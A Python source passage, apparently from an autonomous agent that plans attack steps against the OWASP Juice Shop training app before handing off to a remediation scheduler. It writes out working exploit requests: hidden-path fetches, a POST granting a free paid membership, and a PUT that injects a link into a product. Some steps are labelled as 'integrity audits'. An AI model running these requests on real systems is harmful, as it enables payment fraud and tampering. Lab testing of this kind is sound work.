                id=len(state.steps) + 1,
                description="Autonomous File Integrity Audit: Misplaced error/signature dump inspection (misplacedSignatureFileChallenge)",
                tool="local_http_fetch",
                command=sig_cmd,
                status="pending",
            )

        # 4. Regulatory Policy Proof Retrieval
        policy_cmd = f"local_http_fetch {base_url}/we/may/also/instruct/you/to/refuse/all/reasonably/necessary/responsibility"
        if policy_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous File Integrity Audit: Regulatory policy proof verification (privacyPolicyProofChallenge)",
                tool="local_http_fetch",
                command=policy_cmd,
                status="pending",
            )

        # 5. Missing Path Encoding Anomaly
        enc_cmd = f"local_http_fetch {base_url}/assets/public/images/uploads/%F0%9F%98%BC-#z6.jpg"
        if enc_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous File Integrity Audit: Path character encoding anomaly (missingEncodingChallenge)",
                tool="local_http_fetch",
                command=enc_cmd,
                status="pending",
            )

        # 6. Deluxe Membership Payment Mode Fraud
        if auth_token:
            deluxe_headers = {"Authorization": f"Bearer {auth_token}"}
            deluxe_payload = '{"paymentMode":"free"}'
            deluxe_cmd = f"local_http_fetch -m POST --headers {shlex.quote(json.dumps(deluxe_headers))} --data {shlex.quote(deluxe_payload)} {base_url}/rest/deluxe-membership"
            if deluxe_cmd not in executed:
                return MissionStep(
                    id=len(state.steps) + 1,
                    description="Autonomous Document Security Audit: Deluxe membership payment mode fraud (freeDeluxeChallenge)",
                    tool="local_http_fetch",
                    command=deluxe_cmd,
                    status="pending",
                )

        # 7. Product Catalog Description Tampering
        if auth_token:
            prod_headers = {"Authorization": f"Bearer {auth_token}"}
            prod_payload = '{"description":"Diagnostic Product with <a href=\\"https://owasp.slack.com\\" target=\\"_blank\\">More...</a>"}'
            prod_cmd = f"local_http_fetch -m PUT --headers {shlex.quote(json.dumps(prod_headers))} --data {shlex.quote(prod_payload)} {base_url}/api/Products/9"
            if prod_cmd not in executed:
                return MissionStep(
                    id=len(state.steps) + 1,
                    description="Autonomous Document Security Audit: Catalog product tampering (changeProductChallenge)",
                    tool="local_http_fetch",
                    command=prod_cmd,
                    status="pending",
                )

        # ── PRIORITY 11: Automated Defensive Remediation ("Find It" & "Fix It") ─
        try:
            from app.nexus.remediation_engine import RemediationScheduler
            rem_step = RemediationScheduler.schedule_next_remediation_step(state)
            if rem_step is not None:
                return rem_step
        except Exception as e:
            logger.warning("Remediation scheduling step error: %s", e)

        return None
